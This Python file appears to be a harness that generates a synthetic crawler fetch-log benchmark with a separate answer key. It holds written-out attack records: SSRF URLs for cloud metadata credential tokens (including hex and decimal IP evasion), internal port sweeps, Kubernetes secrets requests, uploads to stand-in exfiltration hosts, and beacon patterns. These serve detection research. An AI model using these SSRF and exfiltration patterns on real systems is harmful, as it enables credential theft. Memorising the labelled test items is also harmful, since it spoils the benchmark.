"""Harness: P-CRAWLBENCH (PREREG-v14-ADDENDUM-13), a realistic synthetic
crawler fetch-log benchmark. One underlying crawl per seed, rendered in
three real public layouts (Heritrix 3 crawl.log, a crawler service's JSON
lines, a CSV fetch-status export). Labels are kept apart from the text and
say, per layout, whether an instance is representable and whether it is
evasive there.

Benign realism built in on purpose: host-affinity partitioning (one worker
per host) with a fixed per-host crawl delay, which is periodic traffic to a
host nobody else talks to (beacon shaped); daily host discovery; robots.txt;
status mix incl. DNS failures and timeouts; large binaries; twins for every
attack family (own ingest API uploads, RSS polling, internal health checks,
public pages with "meta-data" in the path).
"""
from __future__ import annotations

import hashlib
import json
import math
import random
from datetime import datetime, timedelta, timezone

BASE = datetime(2026, 11, 30, tzinfo=timezone.utc)    # a Monday
DAYS = 14
SCORED = (10, 11, 12, 13)
N_WORKERS = 24
N_HOSTS = 20000
LAYOUTS = ("heritrix", "jsonl", "csv")
DEV_SEED = 20261210
TEST_SEEDS = (20261211, 20261212, 20261213)
UA = "ExampleBot/3.1 (+https://crawler.example/bot)"


def day_iso(d: int) -> str:
    return (BASE + timedelta(days=d)).date().isoformat()


def _h(s: str) -> int:
    return int(hashlib.sha256(s.encode()).hexdigest()[:12], 16)


def worker_name(i: int) -> str:
    return f"crawl-{i:02d}"


def thread_name(i: int) -> str:
    return f"#{i:03d}"


class _Crawl:
    def __init__(self, seed: int):
        self.rng = random.Random(seed)
        self.fetches = []     # (day, sec, worker_idx, method, url, status, req_b, resp_b, dst_ip, mime, dur_ms)
        self.labels = []

    def fetch(self, d, sec, w, url, status=200, method="GET", req_b=420, resp_b=None, dst_ip=None,
              mime="text/html", dur_ms=None):
        rng = self.rng
        if resp_b is None:
            resp_b = int(rng.lognormvariate(9.6, 1.0))
        host = url.split("://", 1)[1].split("/", 1)[0].split(":")[0]
        if dst_ip is None:
            hv = _h(host)
            dst_ip = f"{23 + hv % 170}.{(hv >> 8) % 256}.{(hv >> 16) % 256}.{1 + (hv >> 24) % 254}"
        if dur_ms is None:
            dur_ms = int(rng.lognormvariate(5.5, 0.6))
        self.fetches.append((d, round(sec, 3), w, method, url, status, req_b, resp_b, dst_ip, mime, dur_ms))

    def label(self, w, d, sub, tactic, variant, repr_in=LAYOUTS, evasive_in=()):
        self.labels.append({"worker": w, "day": day_iso(d), "sub": sub, "tactic": tactic, "variant": variant,
                            "repr_in": sorted(repr_in), "evasive_in": sorted(evasive_in)})


def _zipf_pick(rng, n, s=1.1):
    # inverse-CDF approximation of a Zipf-like rank, deterministic via rng
    u = rng.random()
    return min(n - 1, int(n ** u ** (1 / s)) - 1 if u > 0 else 0)


def _benign(c: _Crawl):
    rng = c.rng
    hosts = [f"{w}{i}.{tld}" for i, (w, tld) in enumerate(
        (rng.choice(("news", "shop", "blog", "docs", "forum", "city", "wiki", "travel", "food", "tech")),
         rng.choice(("example.com", "example.org", "example.net", "example.io"))) for _ in range(N_HOSTS))]
    owner = {h: _h(h) % N_WORKERS for h in hosts}
    delay = {h: (5, 10, 15, 30, 60)[_h(h + "d") % 5] for h in hosts}
    paths = ("", "about", "news", "contact", "products", "blog", "search?q=x", "p/{}", "a/{}.html", "files/{}.pdf")
    for d in range(DAYS):
        pool = 6000 + 1000 * d                     # hosts discovered so far
        for w in range(N_WORKERS):
            mine = [h for h in hosts[:pool] if owner[h] == w]
            for _ in range(rng.randint(10, 16)):   # hosts this worker visits today
                h = mine[_zipf_pick(rng, len(mine))]
                t = rng.uniform(0, 80000)
                c.fetch(d, t, w, f"https://{h}/robots.txt", status=rng.choice((200, 200, 200, 404)),
                        resp_b=rng.randint(80, 4000), mime="text/plain")
                n = rng.randint(5, 60)
                for k in range(n):
                    t += delay[h] * rng.uniform(0.95, 1.05) + 0.2
                    p = rng.choice(paths).format(rng.randint(1, 9999))
                    st = rng.choices((200, 301, 302, 404, 403, 429, 500, 503, -1, -4),
                                     (75, 4, 4, 8, 2, 1, 1, 1, 2, 2))[0]
                    mime = "application/pdf" if p.endswith(".pdf") else "text/html"
                    rb = int(rng.lognormvariate(11.5, 1.2)) if mime == "application/pdf" else None
                    if rng.random() < 0.002:
                        mime, rb, p = "video/mp4", rng.randint(50_000_000, 500_000_000), f"media/{k}.mp4"
                    c.fetch(d, t, w, f"https://{h}/{p}", status=st, resp_b=0 if st < 0 else rb, mime=mime)
            # twin: results upload to the crawler's own ingest API, every 4 h, every worker
            for k in range(6):
                c.fetch(d, k * 14400 + 30 + w, w, "https://ingest.crawler.example/v1/batch", status=202,
                        method="POST", req_b=rng.randint(8_000_000, 20_000_000), resp_b=200,
                        dst_ip="10.0.0.20", mime="application/json")
            # twin: internal health check every 5 min, every worker
            for k in range(288):
                c.fetch(d, k * 300 + 7 + w, w, "http://10.0.0.5:8080/health", status=200, resp_b=64,
                        dst_ip="10.0.0.5", mime="application/json", dur_ms=3)
        # twin: one worker polls RSS feeds every 15 min (one feed is new on day 11)
        for feed in ("https://feeds.newswire.example.com/rss.xml", "https://blog.vendor.example.org/feed"):
            for k in range(96):
                c.fetch(d, k * 900 + 11, 3, feed, resp_b=rng.randint(20000, 60000), mime="application/rss+xml")
        if d >= 11:
            for k in range(96):
                c.fetch(d, k * 900 + 13, 3, "https://new-feed.cityhall.example.net/rss", resp_b=30000,
                        mime="application/rss+xml")
        # twin: public documentation pages with "meta-data" / "metadata" in the path
        for k in range(rng.randint(2, 6)):
            c.fetch(d, rng.uniform(0, 86000), rng.randrange(N_WORKERS),
                    f"https://docs.cloudvendor.example.com/latest/meta-data/{rng.choice(('ami-id', 'hostname', 'iam'))}")
            c.fetch(d, rng.uniform(0, 86000), rng.randrange(N_WORKERS),
                    f"https://wiki{k}.example.org/computeMetadata/v1/howto")


def _attacks(c: _Crawl):
    rng = c.rng
    used = set()

    def pick(d):
        while True:
            w = rng.randrange(N_WORKERS)
            if (w, d) not in used:
                used.add((w, d))
                return w

    def when():
        return rng.uniform(3600, 70000)

    for _rep in range(2):
        # --- T1552.005 cloud metadata via SSRF
        d = rng.choice(SCORED); w = pick(d); t = when()
        c.fetch(d, t, w, "http://169.254.169.254/latest/meta-data/iam/security-credentials/", resp_b=40,
                dst_ip="169.254.169.254", mime="text/plain")
        c.fetch(d, t + 2, w, "http://169.254.169.254/latest/meta-data/iam/security-credentials/crawler-role",
                resp_b=1300, dst_ip="169.254.169.254", mime="text/plain")
        c.label(w, d, "T1552.005", "Credential Access", "aws_imdsv1_creds")
        d = rng.choice(SCORED); w = pick(d); t = when()
        c.fetch(d, t, w, "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
                resp_b=900, dst_ip="169.254.169.254", mime="application/json")
        c.label(w, d, "T1552.005", "Credential Access", "gce_metadata_token")
        d = rng.choice(SCORED); w = pick(d); t = when()
        c.fetch(d, t, w, "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01"
                         "&resource=https://management.azure.com/", resp_b=1600, dst_ip="169.254.169.254",
                mime="application/json")
        c.label(w, d, "T1552.005", "Credential Access", "azure_identity_token")
        d = rng.choice(SCORED); w = pick(d); t = when()
        c.fetch(d, t, w, f"https://redir{rng.randint(1, 999)}.attacker.example/r", status=302, resp_b=0)
        c.fetch(d, t + 1, w, "http://169.254.169.254/latest/meta-data/iam/security-credentials/crawler-role",
                resp_b=1300, dst_ip="169.254.169.254", mime="text/plain")
        c.label(w, d, "T1552.005", "Credential Access", "redirect_to_imds")
        d = rng.choice(SCORED); w = pick(d); t = when()
        c.fetch(d, t, w, "http://2852039166/latest/meta-data/iam/security-credentials/crawler-role",
                resp_b=1300, dst_ip="169.254.169.254", mime="text/plain")
        c.label(w, d, "T1552.005", "Credential Access", "decimal_ip_host", repr_in=("jsonl", "csv"))
        d = rng.choice(SCORED); w = pick(d); t = when()
        c.fetch(d, t, w, "http://0xa9fea9fe/latest/meta-data/iam/security-credentials/crawler-role",
                resp_b=1300, dst_ip="169.254.169.254", mime="text/plain")
        c.label(w, d, "T1552.005", "Credential Access", "hex_ip_host", evasive_in=("heritrix",))
        # --- T1046 internal service discovery via SSRF
        d = rng.choice(SCORED); w = pick(d); t = when()
        for k in range(rng.randint(15, 40)):
            net = rng.choice(("10.0.{}.{}", "10.1.{}.{}", "172.16.{}.{}", "192.168.{}.{}"))
            ip = net.format(rng.randint(0, 9), rng.randint(1, 254))
            port = rng.choice((22, 80, 443, 2375, 3306, 5432, 6379, 8080, 8443, 9200, 27017))
            c.fetch(d, t + k * rng.uniform(1, 6), w, f"http://{ip}:{port}/", status=rng.choice((-2, -2, 200, 404)),
                    resp_b=rng.choice((0, 0, 300)), dst_ip=ip)
        c.label(w, d, "T1046", "Discovery", "internal_port_sweep")
        # --- T1613 container / cluster API via SSRF
        d = rng.choice(SCORED); w = pick(d); t = when()
        c.fetch(d, t, w, "http://127.0.0.1:2375/containers/json", resp_b=5200, dst_ip="127.0.0.1",
                mime="application/json")
        c.fetch(d, t + 3, w, "https://kubernetes.default.svc/api/v1/secrets", status=200, resp_b=48000,
                dst_ip="10.96.0.1", mime="application/json")
        c.label(w, d, "T1613", "Discovery", "docker_k8s_api")
        # --- T1567 exfiltration (uploads are not representable in heritrix)
        jc = ("jsonl", "csv")
        d = rng.choice(SCORED); w = pick(d); t = when()
        c.fetch(d, t, w, f"https://drop-{rng.randint(100, 999)}.s3.amazonaws.com/a.tar", status=200, method="PUT",
                req_b=rng.randint(200_000_000, 400_000_000), resp_b=300, dst_ip="52.217.10.5",
                mime="application/xml")
        c.label(w, d, "T1567.002", "Exfiltration", "s3_put", repr_in=jc)
        d = rng.choice(SCORED); w = pick(d); t = when()
        for k in range(5):
            c.fetch(d, t + 60 * k, w, "https://pastebin.com/api/api_post.php", method="POST",
                    req_b=2_000_000, resp_b=120, dst_ip="104.20.67.143", mime="text/plain")
        c.label(w, d, "T1567.003", "Exfiltration", "paste_5x2MB", repr_in=jc)
        d = rng.choice(SCORED); w = pick(d); t = when()
        c.fetch(d, t, w, f"https://files.{rng.randint(10, 99)}rare.example.net/up", method="POST",
                req_b=60_000_000, resp_b=120, mime="text/plain")
        c.label(w, d, "T1567", "Exfiltration", "rare_host_post_60MB", repr_in=jc)
        d = rng.choice(SCORED); w = pick(d); t = when()
        host = f"sink{rng.randint(10, 99)}.drip.example.net"
        for k in range(30):
            c.fetch(d, t + 600 * k, w, f"https://{host}/u", method="POST", req_b=400_000, resp_b=90,
                    mime="text/plain")
        c.label(w, d, "T1567", "Exfiltration", "drip_12MB", repr_in=jc, evasive_in=jc)
        # --- T1071.001 beacon from a taken-over worker
        d = rng.choice(SCORED); w = pick(d)
        host = f"cdn-{rng.randint(10, 99)}.pixel.example.net"
        t = 0.0
        while t < 86000:
            t += 120 * rng.uniform(0.9, 1.1)
            c.fetch(d, t, w, f"https://{host}/p.gif", resp_b=43, mime="image/gif")
        c.label(w, d, "T1071.001", "Command and Control", "beacon_120s_jit10")
        d = rng.choice(SCORED); w = pick(d)
        host = f"api-{rng.randint(10, 99)}.sync.example.net"
        t = 36000.0
        while t < 36000 + 8 * 3600:
            t += rng.expovariate(1 / 120)
            c.fetch(d, t, w, f"https://{host}/v2/s", resp_b=60, mime="application/json")
        c.label(w, d, "T1071.001", "Command and Control", "beacon_exp_8h", evasive_in=LAYOUTS)


def generate(seed: int) -> tuple[list, list]:
    """(fetches sorted by time, labels) for one seed."""
    c = _Crawl(seed)
    _benign(c)
    _attacks(c)
    c.fetches.sort(key=lambda f: (f[0], f[1], f[2], f[4]))
    return c.fetches, c.labels


def _ts(d, sec):
    t = BASE + timedelta(days=d, seconds=sec)
    return t.strftime("%Y-%m-%dT%H:%M:%S.") + f"{t.microsecond // 1000:03d}Z"


def render(fetches: list, layout: str) -> str:
    """The text of one layout. heritrix: GET fetches only (Heritrix logs
    crawl fetches, not uploads or health checks of other services)."""
    out = []
    if layout == "csv":
        out.append("time,fetcher,method,url,http_status,bytes_sent,bytes_received,remote_ip,mime")
    for (d, sec, w, method, url, status, req_b, resp_b, ip, mime, dur) in fetches:
        if layout == "heritrix":
            if method != "GET" or url.startswith("http://10.0.0.5:"):
                continue
            t = BASE + timedelta(days=d, seconds=sec)
            begin = t.strftime("%Y%m%d%H%M%S") + f"{t.microsecond // 1000:03d}"
            digest = "sha1:" + hashlib.sha1(f"{url}{d}".encode()).hexdigest()[:32].upper() if status > 0 else "-"
            out.append(f"{_ts(d, sec)} {status:5d} {resp_b:10d} {url} L {'-'} {mime} "
                       f"{thread_name(w)} {begin}+{dur} {digest} - -")
        elif layout == "jsonl":
            out.append(json.dumps({"ts": _ts(d, sec), "worker": worker_name(w), "method": method, "url": url,
                                   "status": status, "req_bytes": req_b, "resp_bytes": resp_b, "dst_ip": ip,
                                   "duration_ms": dur, "ua": UA}, sort_keys=True))
        else:
            out.append(f"{_ts(d, sec)},{worker_name(w)},{method},{url},{status},{req_b},{resp_b},{ip},{mime}")
    return "\n".join(out) + "\n"


def entity_in(layout: str, worker_idx: int) -> str:
    """How a worker is named in a layout (heritrix logs the thread)."""
    return thread_name(worker_idx) if layout == "heritrix" else worker_name(worker_idx)
